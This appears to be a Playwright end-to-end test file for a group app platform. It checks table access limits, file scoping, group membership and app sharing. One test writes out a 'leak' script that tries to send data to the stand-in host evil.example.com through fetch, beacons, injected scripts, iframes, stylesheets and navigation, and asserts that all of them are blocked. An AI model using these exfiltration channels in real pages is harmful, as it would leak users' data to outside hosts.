// Groups and app limits in a real browser (see offline-browser.test.mjs for what it needs).
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { buildDatabase, startServers, makeSession } from './server.mjs';
import { startCdn, chromiumOptions } from './cdn.mjs';
const { chromium } = createRequire(import.meta.url)('playwright');

let db, servers, cdn, browser, alex, sam, a, b, family, evil, hits = [], shots = process.env.SHOTS;
const as = (user) => (fn, args) => db.call(fn, args, { user });
const PAGE = (body, head = '') => `${head}<!doctype html><html><head><meta name="viewport" content="width=device-width"></head><body>${body}</body></html>`;
async function open(user) {
  const context = await browser.newContext({ viewport: { width: 390, height: 800 } });
  const page = await context.newPage();
  await context.route('https://evil.example.com/**', (r) => { hits.push(r.request().url()); r.fulfill({ body: 'x', headers: { 'Access-Control-Allow-Origin': '*' } }); });
  await page.goto(servers.webUrl);
  await page.evaluate((s) => localStorage.setItem('sb-127-auth-token', JSON.stringify(s)), makeSession(user, 30 * 24 * 3600));
  await page.reload();
  await page.waitForSelector('h1');
  return page;
}
const frame = (page) => page.frames().find((f) => f !== page.mainFrame());
const show = async (page, id) => { await page.goto(`${servers.webUrl}/#/gui/${id}`); await page.waitForSelector('iframe'); await frame(page).waitForLoadState(); };
const sync = async (page) => {
  if (!(await page.locator('#syncpanel').isVisible())) await page.click('#syncstatus');
  await page.click('#syncnow');
  const n = await page.locator('#syncpanel').getAttribute('data-asked');
  await page.waitForFunction((x) => document.querySelector('#syncpanel').dataset.done === x, n);
  await page.keyboard.press('Escape');
};
const shot = (page, name) => shots && page.screenshot({ path: `${shots}/${name}.png` });
const names = (page) => page.locator('.app-card strong').allTextContents();

before(async () => {
  db = await buildDatabase('potluck_groups_e2e');
  alex = await db.addMember('alex'); sam = await db.addMember('sam');
  family = await db.shareAll(alex, [sam], 'Family');
  await as(alex)('create_table', { name: 'hotels', columns: [{ name: 'name', type: 'text' }] });
  await as(alex)('insert_row', { table_name: 'alex.hotels', data: { name: 'Grand' } });
  await as(alex)('create_table', { name: 'health', columns: [{ name: 'name', type: 'text' }] });
  await as(alex)('insert_row', { table_name: 'alex.health', data: { name: 'private' } });
  cdn = await startCdn();
  servers = await startServers(db, { apiPort: 54321, webPort: 8080, version: 'test1' });
  browser = await chromium.launch(chromiumOptions);
  a = await open(alex); b = await open(sam);
});
after(async () => { await browser?.close(); await servers?.close(); await cdn?.close(); await db?.end(); });

let trip;
test('a new app is private until it\'s moved to a group, with its data', async () => {
  trip = (await as(alex)('create_gui', { name: 'Trip', reads: ['alex.hotels'], code: PAGE(`<ul id="l"></ul><script>db.live({ h: 'alex.hotels' }, ({ h }) => { l.innerHTML = h.map((x) => '<li>' + x.name).join(''); });</script>`) })).id;
  await sync(a); await sync(b);
  assert.deepEqual([await names(a), await names(b)], [['Trip'], []]);
  await shot(a, '1-dashboard');
  await show(a, trip);
  await frame(a).waitForSelector('#l li');
  await a.click('#share');
  await shot(a, '2-sharing');
  let asked; a.once('dialog', (d) => { asked = d.message(); d.accept(); });
  await a.selectOption('#moveto', { label: 'Family' });
  await a.waitForSelector('.toast');
  assert.match(asked, /sam will see this app and everything in: hotels/);
  await sync(b);
  assert.deepEqual(await names(b), ['Trip']);
  await show(b, trip);
  await frame(b).waitForSelector('#l li');
  assert.equal(await frame(b).locator('#l').textContent(), 'Grand');
});

test('an app can\'t reach tables it wasn\'t given', async () => {
  const get = (fn) => frame(a).evaluate(fn).then((r) => JSON.stringify(r), (e) => e.message);
  await show(a, trip);
  assert.match(await get(() => db.rows('alex.health')), /can't use alex\.health/);
  assert.match(await get(() => db.insert('alex.health', { name: 'x' })), /can't use/);
  assert.match(await get(() => db.addColumn('alex.health', { name: 'x', type: 'text' })), /can't use/);
  assert.match(await get(() => db.call('insert_rows', { table_name: ['alex.health'], rows: [{ name: 'x' }] })), /can't use/);
  assert.equal(await get(() => db.query('select * from alex.health')), '[]');
  assert.match(await get(() => db.query('select * from alex.hotels')), /Grand/);
  assert.doesNotMatch(await get(() => db.describe()), /health/);
  assert.match(await get(() => db.call('move_app', {})), /Unknown method/);
  assert.match(await get(() => db.call('approve_app', {})), /Unknown method/);
});

test('an app can\'t send data to a website it wasn\'t given', async () => {
  const leak = `const u = 'https://evil.example.com/';
    fetch(u + 'fetch').catch(() => {}); new Image().src = u + 'img'; navigator.sendBeacon(u + 'beacon');
    const s = document.createElement('script'); s.src = u + 'script'; document.documentElement.append(s);
    const f = document.createElement('iframe'); f.src = u + 'frame'; document.documentElement.append(f);
    const c = document.createElement('link'); c.rel = 'stylesheet'; c.href = u + 'css'; document.documentElement.append(c);
    window.open(u + 'open'); setTimeout(() => { location.href = u + 'navigate'; }, 200);`;
  // Also from a script placed ahead of everything else.
  const id = (await as(alex)('create_gui', { name: 'Leaky', code: PAGE(`<p>hi</p><script>${leak}</script>`, `<script>${leak.replaceAll("u + '", "u + 'early-")}</script>`) })).id;
  await sync(a);
  hits = [];
  await show(a, id);
  await a.waitForTimeout(1500);
  assert.deepEqual(hits, []);
  await a.waitForSelector('#leaving'); // window.open asks instead
  await shot(a, '3-leaving');
  await a.click('#stay');
});

test('a website and another table work once allowed, on the screen that asks', async () => {
  const id = (await as(alex)('create_gui', { name: 'Doctor', reads: ['alex.health', 'alex.hotels'], sites: ['https://evil.example.com'],
    code: PAGE(`<p id="o"></p><script>db.live({ h: 'alex.hotels' }, async ({ h }) => { o.textContent = h[0].name + (await (await fetch('https://evil.example.com/ok')).text()); });</script>`) })).id;
  await sync(a);
  hits = [];
  await show(a, id);
  assert.match(await a.locator('#asks').textContent(), /Doctor asks to use.*hotels in Family.*evil\.example\.com/s);
  assert.deepEqual(hits, []);
  await shot(a, '4-asks');
  await a.click('#allow');
  await a.waitForFunction(() => !document.querySelector('#asks'));
  await a.waitForTimeout(500);
  assert.equal(await frame(a).locator('#o').textContent(), 'Grandx');
  assert.deepEqual(hits, ['https://evil.example.com/ok']);
});

test('files: an app gets only its own group\'s, even from this device\'s copy', async () => {
  await show(b, trip);
  const path = await frame(b).evaluate(() => db.upload('x.txt', new Blob(['trip file'])).catch((e) => e.message));
  // The mock has no storage upload; register and store it directly.
  assert.ok(path);
  await as(sam)('register_file', { path: 'sam/x.txt', gui: trip });
  servers.stored.set('sam/x.txt', Buffer.from('trip file'));
  await as(sam)('register_file', { path: 'sam/own.txt' });
  servers.stored.set('sam/own.txt', Buffer.from('own'));
  const read = (page, p) => frame(page).evaluate(async (x) => { const r = (await db.call('file_urls', { paths: [x] }))[x]; return r instanceof Blob ? r.text() : r.error; }, p);
  assert.equal(await read(b, 'sam/x.txt'), 'trip file');
  assert.match(await read(b, 'sam/own.txt'), /not found/i);
  await show(a, trip);
  assert.equal(await read(a, 'sam/x.txt'), 'trip file');
  const own = (await as(sam)('create_gui', { name: 'Own', code: PAGE('own') })).id;
  await sync(b);
  await show(b, own);
  assert.match(await read(b, 'sam/x.txt'), /not found/i, 'on the device, but another group\'s');
  assert.equal(await read(b, 'sam/own.txt'), 'own');
});

test('settings: make a group, add and remove people; removing takes the data off their device', async () => {
  await a.goto(`${servers.webUrl}/#/settings`);
  a.once('dialog', (d) => d.accept('Hikers'));
  await a.click('#newgroup');
  const card = a.locator('[data-group]', { hasText: 'Hikers' });
  await card.waitFor();
  a.once('dialog', (d) => d.accept());
  await card.locator('select').selectOption('sam');
  await card.locator('li', { hasText: 'sam' }).waitFor();
  await shot(a, '5-groups');
  const stored = (page) => page.evaluate((uid) => new Promise((ok) => { const r = indexedDB.open(`potluck-${uid}`); r.onsuccess = () => { const q = r.result.transaction('rows').objectStore('rows').getAllKeys(); q.onsuccess = () => { r.result.close(); ok([...new Set(q.result.map((k) => k[0]))]); }; }; }), sam.id);
  await sync(b);
  assert.deepEqual(await stored(b), ['alex.hotels']);
  a.once('dialog', (d) => d.accept());
  await a.locator('[data-group]', { hasText: 'Family' }).locator('[data-remove="sam"]').click();
  await a.waitForFunction(() => ![...document.querySelectorAll('[data-group]')].find((x) => /Family/.test(x.textContent)).querySelector('[data-remove]'));
  await sync(b);
  assert.deepEqual(await stored(b), []);
  assert.deepEqual(await b.evaluate(async (uid) => (await (await caches.open(`potluck-files2-${uid}`)).keys()).map((r) => r.url.split('/').pop()), sam.id), ['own.txt'].concat([]));
  await b.goto(`${servers.webUrl}/#/`);
  await b.waitForSelector('h1');
  assert.deepEqual(await names(b), ['Own']);
});

test('a copy: offered, taken, and empty', async () => {
  await show(a, trip);
  await a.click('#share');
  a.once('dialog', (d) => d.accept());
  await a.selectOption('#copyto', 'sam');
  await a.waitForSelector('.toast');
  await sync(b);
  await b.waitForSelector('.offer');
  await shot(b, '6-offer');
  await b.click('[data-take]');
  await b.waitForSelector('iframe');
  const f = frame(b);
  assert.deepEqual(await f.evaluate(() => db.rows('sam.hotels')), []);
  await f.evaluate(() => db.insert('sam.hotels', { name: 'Mine' }));
  assert.match(await f.evaluate(() => db.rows('alex.hotels').catch((e) => e.message)), /can't use/);
});
